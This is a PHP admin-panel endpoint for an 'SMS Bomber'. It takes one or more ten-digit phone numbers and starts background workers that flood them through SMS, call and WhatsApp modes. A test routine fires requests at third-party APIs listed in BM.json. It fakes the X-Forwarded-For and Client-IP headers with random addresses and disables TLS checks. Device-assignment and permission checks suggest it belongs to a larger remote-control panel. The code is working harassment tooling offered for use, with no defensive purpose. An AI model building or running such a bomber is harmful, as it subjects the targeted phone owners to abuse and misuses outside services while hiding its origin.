<?php
ini_set('display_errors', 0);
error_reporting(0);

require_once __DIR__ . "/db.php";
require_once __DIR__ . '/session_check.php';
require_once __DIR__ . '/child_auth_helper.php';

$auth = requireAdminSession($conn);
$isSuperAdmin = !empty($auth['is_superadmin']);
$permissions = $auth['permissions'] ?? [];

header("Content-Type: application/json");

// -----------------------------
// Read input
// -----------------------------
$status     = isset($_POST['status']) ? (int)$_POST['status'] : 1;
$number_raw = trim((string)($_POST["number"] ?? ""));
$deviceId   = trim((string)($_POST['device_id'] ?? ''));
$type       = $_POST['type'] ?? 'mass';
$testMode   = isset($_POST['test_mode']) ? (int)$_POST['test_mode'] : 0;

// Test mode: quick single API test
if ($testMode === 1) {
    require_once __DIR__ . '/bomber_worker.php';

    // Use a test number
    $testNumber = "9876543210";
    $encodedNumber = base64_encode($testNumber);

    // Load BM.json
    $bmPath = __DIR__ . '/../../BM.json';
    if (!file_exists($bmPath)) {
        $bmPath = realpath(__DIR__ . '/../../BM.json');
    }
    if (!$bmPath || !file_exists($bmPath)) {
        echo json_encode(["success" => false, "error" => "BM.json not found"]);
        exit;
    }

    $bmData = json_decode(file_get_contents($bmPath), true);
    if (!is_array($bmData) || empty($bmData)) {
        echo json_encode(["success" => false, "error" => "BM.json empty"]);
        exit;
    }

    // Test first 3 entries
    $results = [];
    foreach (array_slice($bmData, 0, 3) as $index => $entry) {
        if (!isset($entry['url'], $entry['method'])) continue;

        $url = str_replace(['{phone}', '{encoded_phone}'], [$testNumber, $encodedNumber], $entry['url']);
        $method = strtoupper($entry['method']);
        $headers = [];

        if (!empty($entry['headers']) && is_array($entry['headers'])) {
            foreach ($entry['headers'] as $k => $v) {
                $headers[] = "$k: $v";
            }
        }
        $headers[] = "User-Agent: Mozilla/5.0 (Linux; Android 14; Mobile) AppleWebKit/537.36";
        $randIp = mt_rand(103, 182) . '.' . mt_rand(10, 250) . '.' . mt_rand(10, 250) . '.' . mt_rand(2, 254);
        $headers[] = "X-Forwarded-For: $randIp";
        $headers[] = "Client-IP: $randIp";

        $payload = null;
        if (isset($entry['data']) && $entry['data'] !== null) {
            $dataStr = (string)$entry['data'];
            $dataStr = str_replace(['{phone}', '{encoded_phone}'], [$testNumber, $encodedNumber], $dataStr);
            $payload = $dataStr;
        }

        $ch = curl_init();
        curl_setopt($ch, CURLOPT_URL, $url);
        curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
        curl_setopt($ch, CURLOPT_TIMEOUT, 15);
        curl_setopt($ch, CURLOPT_CONNECTTIMEOUT, 10);
        curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
        curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, 0);
        curl_setopt($ch, CURLOPT_FOLLOWLOCATION, true);
        curl_setopt($ch, CURLOPT_MAXREDIRS, 3);

        if ($method === 'POST') {
            curl_setopt($ch, CURLOPT_POST, true);
            if ($payload !== null) curl_setopt($ch, CURLOPT_POSTFIELDS, $payload);
        } elseif ($method === 'GET') {
            curl_setopt($ch, CURLOPT_HTTPGET, true);
        } else {
            curl_setopt($ch, CURLOPT_CUSTOMREQUEST, $method);
            if ($payload !== null) curl_setopt($ch, CURLOPT_POSTFIELDS, $payload);
        }

        if (!empty($headers)) curl_setopt($ch, CURLOPT_HTTPHEADER, $headers);

        $startTime = microtime(true);
        $response = curl_exec($ch);
        $duration = round((microtime(true) - $startTime) * 1000);

        $curlErrno = curl_errno($ch);
        $curlError = curl_error($ch);
        $httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);
        curl_close($ch);

        $results[] = [
            "name" => $entry['name'] ?? 'Unknown',
            "url" => $url,
            "status" => ($curlErrno === 0 && $httpCode < 400) ? "success" : "failed",
            "http_code" => $httpCode,
            "duration_ms" => $duration,
            "curl_error" => $curlError,
            "response_preview" => $response ? substr($response, 0, 100) : null
        ];
    }

    echo json_encode([
        "success" => true,
        "test_mode" => true,
        "results" => $results
    ]);
    exit;
}

if (!$isSuperAdmin) {
    if (empty($permissions['can_bomber']) && empty($permissions['can_send_sms']) && empty($permissions['menu_bomber'])) {
        http_response_code(403);
        echo json_encode(["success" => false, "error" => "Permission denied: Cannot dispatch SMS Bomber"]);
        exit;
    }
    if (!empty($deviceId)) {
        $devRecord = verifySubAdminDeviceAccess($conn, $auth, $deviceId);
        if (!$devRecord) {
            http_response_code(403);
            echo json_encode(["success" => false, "error" => "Access Denied: Device not assigned to you"]);
            exit;
        }
        if (!empty($devRecord['is_frozen'])) {
            http_response_code(400);
            echo json_encode(["success" => false, "error" => "Device unreachable: Application service has been removed or uninstalled."]);
            exit;
        }
    }
}

// -----------------------------
// 🛑 STOP REQUEST ($status === 0)
// Immediately kill process and remove PID file without requiring phone number
// -----------------------------
if ($status === 0) {
    $pidKey  = preg_replace('/[^a-zA-Z0-9_\-]/', '', $deviceId ?: $number_raw);
    $pidFiles = glob(sys_get_temp_dir() . '/bomber_' . $pidKey . '*.pid') ?: [];
    $mainPidFile = sys_get_temp_dir() . '/bomber_' . $pidKey . '.pid';
    if (!in_array($mainPidFile, $pidFiles)) {
        $pidFiles[] = $mainPidFile;
    }

    foreach ($pidFiles as $pf) {
        if (file_exists($pf)) {
            $oldPid = (int)trim(@file_get_contents($pf));
            if ($oldPid > 0) {
                @exec("kill -9 $oldPid > /dev/null 2>&1");
            }
            @unlink($pf);
        }
    }

    $logStmt = $conn->prepare("INSERT INTO command_logs (device_id, command_type, command_data) VALUES (?, 'bomber', ?)");
    if ($logStmt) {
        $dataforLog = ["status" => "Bomber Stopped", "number" => $number_raw ?: "DEVICE_$deviceId"];
        $cmdData = json_encode($dataforLog, JSON_UNESCAPED_UNICODE);
        $logDevId = $deviceId ?: 'BOMBER';
        $logStmt->bind_param("ss", $logDevId, $cmdData);
        $logStmt->execute();
        $logStmt->close();
    }

    echo json_encode([
        "success" => true,
        "message" => "Bombing Stopped."
    ]);
    exit;
}

// -----------------------------
// 🚀 START REQUEST ($status === 1)
// Validate and normalize phone numbers (supports multiple numbers separated by comma)
// -----------------------------
if (!$number_raw) {
    echo json_encode([
        "success" => false,
        "error" => "No number provided."
    ]);
    exit;
}

$raw_list = explode(",", $number_raw);
$valid_numbers = [];

foreach ($raw_list as $item) {
    $clean = preg_replace("/\D/", "", trim($item));
    if (str_starts_with($clean, "91") && strlen($clean) > 10) {
        $clean = substr($clean, 2);
    }
    if (str_starts_with($clean, "0") && strlen($clean) > 10) {
        $clean = substr($clean, 1);
    }
    if (strlen($clean) === 10) {
        $valid_numbers[] = $clean;
    }
}

$valid_numbers = array_values(array_unique($valid_numbers));

if (empty($valid_numbers)) {
    echo json_encode([
        "success" => false,
        "error" => "Invalid mobile number(s) after formatting."
    ]);
    exit;
}

// -----------------------------
// 🔹 LOG START COMMAND
// -----------------------------
$statusText = match ($type) {
    'sms'  => 'SMS Bomber Started',
    'call' => 'CALL Bomber Started',
    'ap'   => 'WHATSAPP Bomber Started',
    default => 'ALL Bomber Started'
};

$dataforLog = [
    "status" => $statusText,
    "number" => implode(", ", $valid_numbers)
];

$commandData = json_encode($dataforLog, JSON_UNESCAPED_UNICODE);
$commandType = 'bomber';

$logStmt = $conn->prepare("
    INSERT INTO command_logs (device_id, command_type, command_data)
    VALUES (?, ?, ?)
");
if ($logStmt) {
    $logDevId = $deviceId ?: 'BOMBER';
    $logStmt->bind_param("sss", $logDevId, $commandType, $commandData);
    $logStmt->execute();
    $logStmt->close();
}

// Helper to locate CLI binary (avoiding php-fpm which rejects -f flag)
function get_php_cli_binary(): string {
    if (defined('PHP_BINDIR') && PHP_BINDIR) {
        $candidate = rtrim(PHP_BINDIR, '/\\') . DIRECTORY_SEPARATOR . 'php';
        if (@is_file($candidate) && @is_executable($candidate)) {
            return $candidate;
        }
    }
    if (defined('PHP_BINARY') && PHP_BINARY && !preg_match('/(fpm|cgi)/i', PHP_BINARY)) {
        if (@is_file(PHP_BINARY) && @is_executable($PHP_BINARY)) {
            return PHP_BINARY;
        }
    }
    foreach (['/usr/bin/php', '/usr/local/bin/php', '/opt/homebrew/bin/php', '/bin/php'] as $p) {
        if (@is_file($p) && @is_executable($p)) {
            return $p;
        }
    }
    return 'php';
}

// PID key for tracking and stopping
$pidKey = preg_replace('/[^a-zA-Z0-9_\-]/', '', $deviceId ?: implode('_', $valid_numbers));
$mainPidFile = sys_get_temp_dir() . '/bomber_' . $pidKey . '.pid';

// START request ($status === 1): kill any old running processes first
$existingFiles = glob(sys_get_temp_dir() . '/bomber_' . $pidKey . '*.pid') ?: [];
if (!in_array($mainPidFile, $existingFiles)) {
    $existingFiles[] = $mainPidFile;
}
foreach ($existingFiles as $ef) {
    if (file_exists($ef)) {
        $oldPid = (int)trim(@file_get_contents($ef));
        if ($oldPid > 0) {
            @exec("kill -9 $oldPid > /dev/null 2>&1");
        }
        @unlink($ef);
    }
}

// Detect environment and adjust settings accordingly
$isLiveEnv = !in_array($_SERVER['REMOTE_ADDR'] ?? '', ['127.0.0.1', '::1'])
    && !str_contains($_SERVER['HTTP_HOST'] ?? '', 'localhost')
    && php_sapi_name() !== 'cli';

// Log environment info for debugging
error_log("BOMBER DEBUG: isLiveEnv=" . ($isLiveEnv ? 'true' : 'false')
    . " execAvailable=" . (function_exists('exec') && !in_array('exec', array_map('trim', explode(',', (string)ini_get('disable_functions')))) ? 'true' : 'false')
    . " fastcgi=" . (function_exists('fastcgi_finish_request') ? 'true' : 'false')
    . " phpBinary=" . get_php_cli_binary()
    . " REMOTE_ADDR=" . ($_SERVER['REMOTE_ADDR'] ?? 'unknown')
    . " HTTP_HOST=" . ($_SERVER['HTTP_HOST'] ?? 'unknown'));

$isExecAvailable = function_exists('exec') && !in_array('exec', array_map('trim', explode(',', (string)ini_get('disable_functions'))));
$startedAsync = false;

if ($isExecAvailable) {
    $workerScript = escapeshellarg(__DIR__ . '/bomber_worker.php');
    $argType      = escapeshellarg($type);
    $argDeviceId  = escapeshellarg($deviceId);
    $phpBinary    = escapeshellcmd(get_php_cli_binary());

    foreach ($valid_numbers as $targetNum) {
        $subPidFile = sys_get_temp_dir() . '/bomber_' . $pidKey . '_' . $targetNum . '.pid';
        @file_put_contents($subPidFile, getmypid());

        $argNumber  = escapeshellarg($targetNum);
        $argPidFile = escapeshellarg($subPidFile);

        $cmd = "$phpBinary -f $workerScript $argNumber $argType $argDeviceId $argPidFile > /dev/null 2>&1 &";
        @exec($cmd);
    }

    @file_put_contents($mainPidFile, getmypid());

    usleep(80000); // 80ms
    $startedAsync = true;

    error_log("BOMBER DEBUG: Started async via exec for " . count($valid_numbers) . " numbers");
}

$numCount = count($valid_numbers);
$successMsg = $numCount > 1
    ? "Bombing Started on {$numCount} numbers (" . implode(", ", $valid_numbers) . ")."
    : "Bombing Started.";

// If background process was successfully started, return immediately
if ($startedAsync) {
    echo json_encode([
        "success" => true,
        "message" => $successMsg
    ]);
    exit;
}

// Fallback: execute inline via worker library without blocking UI
define('BOMBER_INTERNAL_DISPATCH', true);
require_once __DIR__ . '/bomber_worker.php';

// If FastCGI is present, finish HTTP response immediately so client doesn't wait
if (function_exists('fastcgi_finish_request')) {
    echo json_encode([
        "success" => true,
        "message" => $successMsg
    ]);
    fastcgi_finish_request();
    foreach ($valid_numbers as $targetNum) {
        $subPidFile = sys_get_temp_dir() . '/bomber_' . $pidKey . '_' . $targetNum . '.pid';
        execute_bomber_run($targetNum, $type, $subPidFile, 5);
    }
    error_log("BOMBER DEBUG: Completed fastcgi_finish_request path for " . count($valid_numbers) . " numbers");
    exit;
}

// Fallback synchronous run (1 round per number)
foreach ($valid_numbers as $targetNum) {
    $subPidFile = sys_get_temp_dir() . '/bomber_' . $pidKey . '_' . $targetNum . '.pid';
    execute_bomber_run($targetNum, $type, $subPidFile, 1);
}
error_log("BOMBER DEBUG: Completed synchronous path for " . count($valid_numbers) . " numbers");

echo json_encode([
    "success" => true,
    "message" => $successMsg
]);
exit;
